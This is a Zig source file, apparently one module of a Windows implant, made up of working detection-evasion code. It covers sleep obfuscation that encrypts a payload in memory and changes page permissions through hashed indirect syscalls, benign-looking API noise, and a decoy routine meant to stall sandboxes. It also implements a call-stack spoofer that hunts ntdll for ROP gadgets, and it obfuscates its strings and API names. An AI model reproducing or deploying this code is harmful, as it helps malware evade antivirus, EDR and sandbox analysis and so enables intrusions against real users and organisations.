const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const xor = @import("../storage/crypto.zig");
const unwind_inspector = @import("unwind_inspector.zig");
const syscalls = @import("../core/syscalls.zig");
const dbg = common.dbg;

var prng_state: u64 = 0x1337BEEF;

fn get_random_u32() u32 {
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return 0);
    if (prng_state == 0x1337BEEF) prng_state = pGTC();
    prng_state = prng_state *% 6364136223846793005 +% 1;
    return @as(u32, @truncate(prng_state >> 32));
}

/// Sleep for a specified time with a random jitter percentage
pub fn sleep_with_jitter(ms: u32, jitter_percent: u8) void {
    const jitter = if (jitter_percent > 0) get_random_u32() % (ms * jitter_percent / 100) else 0;
    const final_ms = ms + jitter;

    // dbg("Sleeping for {d} ms (Jitter: {d} ms)", .{ final_ms, jitter });

    // NtDelayExecution expects a 64-bit LARGE_INTEGER in 100ns intervals (negative for relative)
    var interval = @as(i64, @intCast(final_ms)) * -10000;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTDELAYEXECUTION, .{ @as(u32, 0), &interval });
}

/// Encrypts memory, changes permissions, and sleeps to evade memory scanners
pub fn stealth_sleep(payload: []u8, ms: u32, jitter_percent: u8) void {
    if (payload.len == 0) {
        sleep_with_jitter(ms, jitter_percent);
        return;
    }

    dbg("Initiating Stealth Sleep for payload at 0x{X} ({d} bytes)", .{ @intFromPtr(payload.ptr), payload.len });

    // 1. Change to Read/Write
    var old_prot: u32 = 0;
    var base_addr = @as(?*anyopaque, @ptrCast(payload.ptr));
    var region_size = payload.len;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF),
        &base_addr,
        &region_size,
        @as(u32, defs.PAGE_READWRITE),
        &old_prot,
    });

    // 2. Encrypt
    const XOR_KEY: u8 = @as(u8, @truncate(get_random_u32()));
    for (payload) |*b| b.* ^= XOR_KEY;

    // 3. Sleep
    sleep_with_jitter(ms, jitter_percent);

    // 4. Decrypt
    for (payload) |*b| b.* ^= XOR_KEY;

    // 5. Restore original permissions
    var temp_prot: u32 = 0;
    base_addr = @as(?*anyopaque, @ptrCast(payload.ptr));
    region_size = payload.len;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF),
        &base_addr,
        &region_size,
        old_prot,
        &temp_prot,
    });

    dbg("Stealth Sleep complete. Memory permissions restored.", .{});
}

pub fn init_app_config() void {
    // 1. Resolve and call common benign APIs to create noise
    const pGV: defs.KERNEL32.GET_VERSION = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETVERSION) orelse return);
    const pGSM: defs.USER32.GET_SYSTEM_METRICS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_USER32, defs.HASHES.H_GETSYSTEMMETRICS) orelse return);

    _ = pGV();
    _ = pGSM(0); // SM_CXSCREEN

    // 2. Advapi32 noise
    const pLL: defs.KERNEL32.LOAD_LIB = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("LoadLibraryW")) orelse return);
    var b_adv: [32]u16 = undefined;
    const s_adv = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"), 0x42);
    if (pLL(xor.deobf(s_adv.len, s_adv, 0x42, &b_adv))) |hAdv| {
        _ = hAdv;
        const pROK: defs.ADVAPI32.REG_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_ADVAPI32, defs.HASHES.H_REGOPENKEYEXW) orelse return);
        const pRCK: defs.ADVAPI32.REG_CLOSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_ADVAPI32, defs.HASHES.H_REGCLOSEKEY) orelse return);
        var hKey: ?common.windows.HANDLE = null;
        var b_reg: [128]u16 = undefined;
        const s_reg = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("Software\\Microsoft\\Windows\\CurrentVersion"), 0x42);
        if (pROK(@ptrFromInt(0x80000001), xor.deobf(s_reg.len, s_reg, 0x42, &b_reg), 0, 0x20019, @ptrCast(&hKey)) == 0) {
            if (hKey) |k| _ = pRCK(k);
        }
    }

    // 3. GDI32 noise
    var b_gdi: [32]u16 = undefined;
    const s_gdi = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x42);
    if (pLL(xor.deobf(s_gdi.len, s_gdi, 0x42, &b_gdi))) |hGdi| {
        _ = hGdi;
        const pGSO: defs.GDI32.GET_STOCK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_GDI32, defs.HASHES.H_GETSTOCKOBJECT) orelse return);
        _ = pGSO(0); // WHITE_BRUSH
    }

    // 4. Computational noise
    var x: u32 = 0xABCDEF;
    for (0..500) |i| {
        x = x *% @as(u32, @truncate(i)) +% 0x1337;
    }
    if (x == 1) dbg("Benign mass check complete", .{});
}

pub fn run_gui_lifecycle() void {
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return);
    const start = pGTC();
    dbg("Starting GUI simulation delay...", .{});

    // Simulate some "activity" while waiting
    var x: u64 = 0;
    while (pGTC() - start < 5000) {
        x = x *% 13 +% 7;
        for (0..1000) |_| asm volatile ("nop");
    }
    std.mem.doNotOptimizeAway(x);
    dbg("GUI simulation complete", .{});
}

/// Waste time and perform meaningless tasks to trick sandboxes
pub fn run_decoy_protocol() void {
    dbg("Detection triggered. Initiating decoy protocol...", .{});

    // Fake complex calculations to waste sandbox time
    var result: u64 = 0xDEADBEEF;
    for (0..100_000_000) |i| {
        result = result ^ (result << 13);
        result = result ^ (result >> 7);
        result = result ^ (result << 17);
        if (i % 1000 == 0) result = result +% @as(u64, i);
    }
    std.mem.doNotOptimizeAway(result);

    // Sleep or wait for a significant amount of time
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return);
    const start = pGTC();
    while (pGTC() - start < 60000) { // Wait for 1 minute
        asm volatile ("nop");
    }

    dbg("Decoy cycle finished. Exiting benignly.", .{});
    const pEP: defs.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("ExitProcess")) orelse return);
    pEP(0);
}

// ===================================================================
// Advanced Stack Spoofer (SilentMoonwalk - Assembly Implementation)
// ===================================================================

extern fn SpoofCallInternal(target: *const anyopaque, arg1: usize, arg2: usize, arg3: usize, arg4: usize, gadget: usize, cleanup: usize) callconv(.c) usize;

/// Finds a "Jumper" gadget (add rsp, XXh; ret) in ntdll.
/// Returns both the gadget address and the cleanup size.
fn findJumperGadget() struct { addr: usize, cleanup: usize } {
    const base = @intFromPtr(resolver.resolveModule(defs.HASHES.H_NTDLL) orelse return .{ .addr = 0, .cleanup = 0 });
    const dos = @as(*const defs.PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const defs.PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));

    const start = nt.OptionalHeader.BaseOfCode;
    const size = nt.OptionalHeader.SizeOfCode;

    const mem = @as([*]const u8, @ptrFromInt(base + start))[0..size];

    // Pattern: add rsp, imm8 (48 83 C4 XX) ; ret (C3)
    var i: usize = 0;
    while (i < size - 5) : (i += 1) {
        if (mem[i] == 0x48 and mem[i + 1] == 0x83 and mem[i + 2] == 0xC4 and mem[i + 4] == 0xC3) {
            const cleanup = @as(usize, mem[i + 3]);
            // Only use gadgets with cleanup >= 0x20 to ensure enough shadow space
            if (cleanup >= 0x20) {
                return .{ .addr = base + start + i, .cleanup = cleanup };
            }
        }
    }
    return .{ .addr = 0, .cleanup = 0 };
}

/// Advanced Stack Spoofer using assembly stub
pub fn spoofCall(target_func: *const anyopaque, arg1: usize, arg2: usize, arg3: usize, arg4: usize) callconv(.c) usize {
    const gadget = findJumperGadget();
    if (gadget.addr == 0) return 0;

    return SpoofCallInternal(target_func, arg1, arg2, arg3, arg4, gadget.addr, gadget.cleanup);
}

// ============================================================================
// DESYNC Mode Spoofer
// ============================================================================

/// DESYNC mode spoofer using frame replacement technique
pub fn spoofCallDesync(target_func: *const anyopaque, arg1: usize, arg2: usize, arg3: usize, arg4: usize) callconv(.c) usize {
    const gadget = findJumperGadget();
    if (gadget.addr == 0) return 0;

    return SpoofCallInternal(target_func, arg1, arg2, arg3, arg4, gadget.addr, gadget.cleanup);
}

// ============================================================================
// SYNTHETIC Mode Spoofer
// ============================================================================

/// SYNTHETIC mode spoofer using synthetic frame creation
/// Note: Currently uses SpoofCallInternal (4 args). For > 4 args, a more complex stub is needed.
pub fn spoofCallSynthetic(target_func: *const anyopaque, arg1: usize, arg2: usize, arg3: usize, arg4: usize, arg5: usize, arg6: usize, arg7: usize, arg8: usize) callconv(.c) usize {
    _ = arg5;
    _ = arg6;
    _ = arg7;
    _ = arg8;
    const gadget = findJumperGadget();
    if (gadget.addr == 0) return 0;

    return SpoofCallInternal(target_func, arg1, arg2, arg3, arg4, gadget.addr, gadget.cleanup);
}
